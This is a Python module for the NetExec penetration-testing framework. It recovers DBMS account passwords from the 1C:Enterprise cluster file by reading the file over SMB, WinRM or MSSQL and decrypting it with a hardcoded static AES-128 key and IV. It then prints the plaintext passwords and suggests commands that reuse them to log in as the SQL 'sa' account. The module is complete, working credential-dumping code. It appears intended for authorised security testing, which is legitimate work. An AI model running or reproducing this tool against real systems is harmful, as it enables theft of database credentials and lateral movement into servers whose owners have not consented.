# Author: cleverg0d
# 1C:Enterprise cluster file credential extractor - NetExec module.
#
# The 1C 8.3 cluster file (1CV8Clst.lst) stores the DBMS account password of every
# infobase reversibly encrypted: base64 -> AES-128-CBC with a static key and IV that
# are identical in every 1C 8.3 cluster. The password is recovered, not cracked.
#
# Three positions, and none of them needs the password it is looking for:
#   smb   - any account that can read the file: a local admin on the 1C server
#           (C$), or read rights on the share that keeps it (e.g. backups)
#   winrm - any account allowed to open a shell: the file is read as base64
#           through PowerShell, so no C$ admin right is needed
#   mssql - any sysadmin login on that host (OPENROWSET, no xp_cmdshell, no writes)
#
# Records are parsed by their markers, not by fixed offsets, so files from 8.2,
# 8.3.x and newer layouts are read the same way. Only real account records are
# reported: other base64 values in the file are cluster session keys, not
# credentials, and claiming them as passwords would be a false finding.
import base64
import re
from binascii import unhexlify
from io import BytesIO

try:
    from Cryptodome.Cipher import AES
except ImportError:  # some distros ship only pycryptodome
    from Crypto.Cipher import AES
from impacket.smbconnection import SessionError

from rich.text import Text

from nxc.console import nxc_console
from nxc.helpers.logger import highlight
from nxc.helpers.misc import CATEGORY

KEY = bytes.fromhex("7D5A39D625A10A476FAD6AB519C4E092")
IV = bytes.fromhex("6D4A7FD2C4A791B48E4296A6B3CF765D")

REL_PATHS = [
    r"Program Files\1cv8\srvinfo\reg_1541\1CV8Clst.lst",
    r"Program Files (x86)\1cv8\srvinfo\reg_1541\1CV8Clst.lst",
    r"ProgramData\1C\1CE\srvinfo\reg_1541\1CV8Clst.lst",
    r"ProgramData\1C\1CE\1CV8\srvinfo\reg_1541\1CV8Clst.lst",
    r"Program Files\1Cv82\srvinfo\reg_1541\1CV8Clst.lst",
    r"Program Files\1cv8\srvinfo\1CV8Clst.lst",
    r"Program Files (x86)\1cv8\srvinfo\1CV8Clst.lst",
    r"ProgramData\1C\1CE\srvinfo\1CV8Clst.lst",
]

SEARCH_ROOTS = ["C:\\Program Files", "C:\\Program Files (x86)", "C:\\ProgramData"]

RECORD_RE = re.compile(r"^\{[0-9a-fA-F-]{36},")
TOKEN_RE = re.compile(rb"[A-Za-z0-9+/]{16,}={0,2}")
FULL_TOKEN_RE = re.compile(r"^[A-Za-z0-9+/]{16,}={0,2}$")
DBMS_TAGS = ("MSSQLServer", "PostgreSQL", "IBMDB2", "Oracle")
# a real credential plaintext looks like: 178056,"Some-Passw0rd"
PLAINTEXT_RE = re.compile(r'^\s*\d+\s*,\s*"([^"]{1,128})"')


def short(token, keep=10):
    """Abbreviate a ciphertext for readable output: head<SNIP>tail."""
    if len(token) <= keep * 2 + 8:
        return token
    return f"{token[:keep]}<SNIP>{token[-keep:]}"
PRINTABLE_RE = re.compile(r"[A-Za-z0-9!@#$%^&*()_+\-=\[\]{};:,.?/|~`]{1,128}")


def decrypt(token):
    """Return (password, plaintext, ciphertext) or None if this is not a credential."""
    try:
        ct = base64.b64decode(token + "=" * (-len(token) % 4))
    except Exception:
        return None
    if len(ct) < 16 or len(ct) % 16:
        return None
    try:
        raw = AES.new(KEY, AES.MODE_CBC, IV).decrypt(ct)
    except Exception:
        return None
    text = raw.decode("utf-8", errors="replace").replace("\ufffd", "").replace("\ufeff", "")
    m = PLAINTEXT_RE.search(text)
    if not m:
        return None
    pwd = m.group(1)
    if not pwd or not PRINTABLE_RE.fullmatch(pwd):
        return None
    return pwd, text, ct


def split_fields(line):
    """Split one cluster record into fields, honouring "" escapes."""
    fields, cur, in_quotes, i = [], [], False, 0
    while i < len(line):
        c = line[i]
        if in_quotes:
            if c == '"':
                if i + 1 < len(line) and line[i + 1] == '"':
                    cur.append('"')
                    i += 2
                    continue
                in_quotes = False
            else:
                cur.append(c)
        else:
            if c == '"':
                in_quotes = True
            elif c == ",":
                fields.append("".join(cur))
                cur = []
            else:
                cur.append(c)
        i += 1
    fields.append("".join(cur))
    return [f.strip() for f in fields]


def decode(data):
    for enc in ("utf-8", "cp1251"):
        try:
            return data.decode(enc)
        except UnicodeDecodeError:
            continue
    return data.decode("utf-8", errors="replace")


def parse_records(data):
    """Parse infobase records: {guid,"name","descr","DBMS","DBSrvr","DB","DBUID","pwd64",...}"""
    rows = []
    for line in decode(data).splitlines():
        line = line.rstrip()
        if not RECORD_RE.match(line) or not any(t in line for t in DBMS_TAGS):
            continue
        fields = split_fields(line)
        if len(fields) < 8 or not FULL_TOKEN_RE.match(fields[7]):
            continue
        rows.append(
            {
                "infobase": fields[1],
                "dbms": fields[3],
                "server": fields[4],
                "database": fields[5],
                "db_user": fields[6] or "-",
                "token": fields[7],
            }
        )
    return rows


class NXCModule:
    """Recover DB credentials stored in the 1C:Enterprise cluster file"""

    name = "1c_cluster"
    description = "Recover DB credentials from the 1C cluster file (1CV8Clst.lst) without knowing them"
    supported_protocols = ["smb", "mssql", "winrm"]
    category = CATEGORY.CREDENTIAL_DUMPING

    def __init__(self):
        self.path = None
        self.share = None
        self.redact = False
        self.tokens = True
        self.label = False
        self.search = False

    def options(self, context, module_options):
        """
        PATH    Explicit path to the cluster file. smb accepts a share-relative path
                or C:\\... ; mssql takes a Windows path. Default: probe install paths.
        SHARE   smb only: share to read instead of C$ (e.g. a backup share).
        REDACT  mask passwords in the output, for public screenshots. Default: false.
        TOKENS  show the ciphertext column next to each password. Default: true.
        LABEL   replace infobase names with INFOBASE_01, INFOBASE_02, ... so a run can
                be published without naming the customer. Default: false.
        SEARCH  winrm only: when the known paths miss, walk Program Files / ProgramData
                for any 1CV8Clst.lst. Default: false.
        """
        self.path = module_options.get("PATH")
        self.share = module_options.get("SHARE")
        self.redact = str(module_options.get("REDACT", "false")).lower() in ("1", "true", "yes")
        self.tokens = str(module_options.get("TOKENS", "true")).lower() in ("1", "true", "yes")
        self.label = str(module_options.get("LABEL", "false")).lower() in ("1", "true", "yes")
        self.search = str(module_options.get("SEARCH", "false")).lower() in ("1", "true", "yes")

    # ------------------------------------------------------------------ readers
    def read_smb(self, context, connection, share, rel_path):
        buf = BytesIO()
        try:
            connection.conn.getFile(share, rel_path, buf.write)
        except (SessionError, Exception) as e:
            context.log.debug(f"1c_cluster: {share}\\{rel_path}: {e}")
            return None
        return buf.getvalue() or None

    def search_smb(self, context, connection, share):
        """Look for <program dir>\\srvinfo\\reg_1541\\1CV8Clst.lst under the usual roots."""
        hits = []
        for parent in SEARCH_ROOTS:
            parent = parent[3:] if parent[1:3] == ":\\" else parent
            try:
                entries = connection.conn.listPath(share, parent)
            except Exception as e:
                context.log.debug(f"1c_cluster: {share}\\{parent}: {e}")
                continue
            for e in entries:
                name = e.get_longname()
                if name in (".", "..") or not e.is_directory():
                    continue
                rel = f"{parent}\\{name}\\srvinfo\\reg_1541\\1CV8Clst.lst"
                if rel not in hits:
                    hits.append(rel)
        return hits

    def read_mssql(self, context, conn, path):
        """Read a file through OPENROWSET in 4000-byte chunks (no xp_cmdshell)."""
        safe = path.replace("'", "''")
        try:
            probe = conn.sql_query(
                f"SELECT DATALENGTH(BulkColumn) AS sz FROM OPENROWSET(BULK '{safe}', SINGLE_BLOB) AS x"
            )
            size = int(probe[0]["sz"])
        except Exception as e:
            context.log.debug(f"1c_cluster: cannot read {path}: {e}")
            return None
        if size <= 0:
            return None
        out = bytearray()
        offset = 1
        while offset <= size:
            q = (
                "SELECT CONVERT(varchar(max), SUBSTRING(BulkColumn, "
                f"{offset}, 4000), 2) AS hx FROM OPENROWSET(BULK '{safe}', SINGLE_BLOB) AS x"
            )
            rows = conn.sql_query(q)
            if not rows or rows[0]["hx"] is None:
                break
            hx = rows[0]["hx"]
            out += unhexlify(hx.decode() if isinstance(hx, bytes) else hx)
            offset += 4000
        return bytes(out)

    def read_winrm(self, context, connection, path):
        """Read the file over WinRM as base64, so codepage does not matter."""
        literal = path.replace("'", "''")
        ps = f"[Convert]::ToBase64String([IO.File]::ReadAllBytes('{literal}'))"
        try:
            out = connection.execute(ps, get_output=True, shell_type="powershell")
        except Exception as e:
            context.log.debug(f"1c_cluster: winrm read {path}: {e}")
            return None
        if not out:
            return None
        blob = "".join(str(out).split())
        try:
            data = base64.b64decode(blob, validate=False)
        except Exception:
            return None
        return data or None

    def search_winrm(self, context, connection):
        """Walk the usual install roots for any copy of the cluster file."""
        roots = ",".join(f"'{r}'" for r in SEARCH_ROOTS)
        ps = (
            f"Get-ChildItem -Path {roots} -Recurse -Filter 1CV8Clst.lst -File "
            "-ErrorAction SilentlyContinue | Select-Object -First 5 -ExpandProperty FullName"
        )
        try:
            out = connection.execute(ps, get_output=True, shell_type="powershell")
        except Exception as e:
            context.log.debug(f"1c_cluster: winrm search: {e}")
            return []
        hits = []
        for line in str(out or "").splitlines():
            line = line.strip()
            if line.lower().endswith("1cv8clst.lst"):
                hits.append(line)
        return hits

    # --------------------------------------------------------------------- main
    def report(self, context, connection, rows, source):
        found = []
        for r in rows:
            res = decrypt(r["token"])
            if not res:
                continue
            pwd, text, ct = res
            found.append(dict(r, password=pwd, plaintext=text, size=len(ct)))

        if not found:
            context.log.fail("1c_cluster: file read but no account credentials inside")
            return

        context.log.success(
            f"1c_cluster: recovered {len(found)} credential "
            f"entr{'y' if len(found) == 1 else 'ies'}"
        )
        context.log.highlight(f"1c_cluster: AES-128-CBC, static 1C 8.3 key {KEY.hex().upper()}")
        context.log.highlight(f"1c_cluster: IV {IV.hex().upper()} - recovered, not cracked")
        # plain ANSI + fixed width: a table that cannot be re-flowed by the terminal
        c_name, c_user, c_pwd, c_tok, c_off, c_bold = (
            "\033[36m", "\033[35m", "\033[1;31m", "\033[2m", "\033[0m", "\033[1m",
        )
        names = [f"INFOBASE_{i:02d}" if self.label else r["infobase"] for i, r in enumerate(found, 1)]
        shown_pwds = [
            ((r["password"][:2] + "*" * 8) if len(r["password"]) > 2 else "*" * 8) if self.redact else r["password"]
            for r in found
        ]
        w_name = max([len("infobase")] + [len(n) for n in names])
        w_user = max([len("user")] + [len(r["db_user"]) for r in found])
        w_pwd = max([len("password")] + [len(x) for x in shown_pwds])
        header = f"  {'infobase':<{w_name}} {'user':<{w_user}} {'password':<{w_pwd}}"
        if self.tokens:
            header += " ciphertext"
        print(f"{c_bold}{header}{c_off}")
        print("  " + "-" * (len(header) - 2))
        for idx, r in enumerate(found, 1):
            shown = shown_pwds[idx - 1]
            name = names[idx - 1]
            line = (
                f"  {c_name}{name:<{w_name}}{c_off} "
                f"{c_user}{r['db_user']:<{w_user}}{c_off} "
                f"{c_pwd}{shown:<{w_pwd}}{c_off}"
            )
            if self.tokens:
                line += f" {c_tok}{short(r['token'], 8)}{c_off}"
            print(line)
        if self.redact:
            context.log.highlight(f"1c_cluster: {len(found)} accounts recovered, REDACT on - passwords masked")
            connection.mark_pwned()
            return
        for pwd in sorted({r["password"] for r in found}):
            context.log.highlight(
                f"1c_cluster: reuse check: nxc mssql {connection.host} -u sa "
                f"-p '{pwd}' --local-auth -q \"SELECT @@VERSION\""
            )
        connection.mark_pwned()

    def on_login(self, context, connection):
        proto = getattr(connection, "protocol", "")
        data, source = None, None

        if proto == "smb":
            if not getattr(connection, "admin_privs", False) and not self.share:
                context.log.fail(
                    "1c_cluster: no admin rights so C$ is closed. Point it at a readable share: "
                    "-o SHARE='BACKUP' PATH='1C\\1CV8Clst.lst'"
                )
                return
            share = self.share or "C$"
            for p in ([self.path] if self.path else REL_PATHS):
                rel = p[3:] if len(p) > 2 and p[1:3] == ":\\" else p
                rel = rel.lstrip("\\")
                blob = self.read_smb(context, connection, share, rel)
                if blob:
                    data, source = blob, f"\\\\{connection.host}\\{share}\\{rel}"
                    context.log.highlight(f"1c_cluster: cluster file found: {source} ({len(blob)} bytes)")
                    break
            if not data and (self.search or not self.path):
                context.log.display("1c_cluster: known paths missed, searching install roots")
                for rel in self.search_smb(context, connection, share):
                    blob = self.read_smb(context, connection, share, rel)
                    if blob:
                        data, source = blob, f"\\\\{connection.host}\\{share}\\{rel}"
                        context.log.highlight(f"1c_cluster: cluster file found: {source} ({len(blob)} bytes)")
                        break

        elif proto == "mssql":
            conn = connection.conn
            try:
                is_sa = bool(int(conn.sql_query("SELECT IS_SRVROLEMEMBER('sysadmin') AS a")[0]["a"]))
            except Exception as e:
                context.log.fail(f"1c_cluster: cannot query role: {e}")
                return
            if not is_sa:
                context.log.fail("1c_cluster: login is not sysadmin, OPENROWSET(BULK) will be denied")
                return
            for wp in ([self.path] if self.path else [f"C:\\{p}" for p in REL_PATHS]):
                blob = self.read_mssql(context, conn, wp)
                if blob:
                    data, source = blob, wp
                    context.log.highlight(f"1c_cluster: cluster file found: {wp} ({len(blob)} bytes)")
                    break
        elif proto == "winrm":
            for wp in ([self.path] if self.path else [f"C:\\{p}" for p in REL_PATHS]):
                blob = self.read_winrm(context, connection, wp)
                if blob:
                    data, source = blob, wp
                    context.log.highlight(f"1c_cluster: cluster file found: {wp} ({len(blob)} bytes)")
                    break
            if not data and (self.search or not self.path):
                context.log.display("1c_cluster: known paths missed, searching install roots")
                for wp in self.search_winrm(context, connection):
                    blob = self.read_winrm(context, connection, wp)
                    if blob:
                        data, source = blob, wp
                        context.log.highlight(f"1c_cluster: cluster file found: {wp} ({len(blob)} bytes)")
                        break
        else:
            context.log.fail(f"1c_cluster: unsupported protocol {proto}")
            return

        if not data:
            context.log.fail(
                "1c_cluster: cluster file not found at common paths. Pass it explicitly: "
                "-o PATH='C:\\Program Files\\1cv8\\srvinfo\\reg_1541\\1CV8Clst.lst'"
            )
            return

        rows = parse_records(data)
        if not rows:
            # A cluster file also holds session and cluster object keys. They decrypt too, so
            # reporting them as credentials would be a false finding: say there is nothing here.
            context.log.fail(
                "1c_cluster: file read, but no infobase with an explicit SQL account in it "
                "(cluster without registered infobases, or an unknown layout)"
            )
            return
        self.report(context, connection, rows, source)
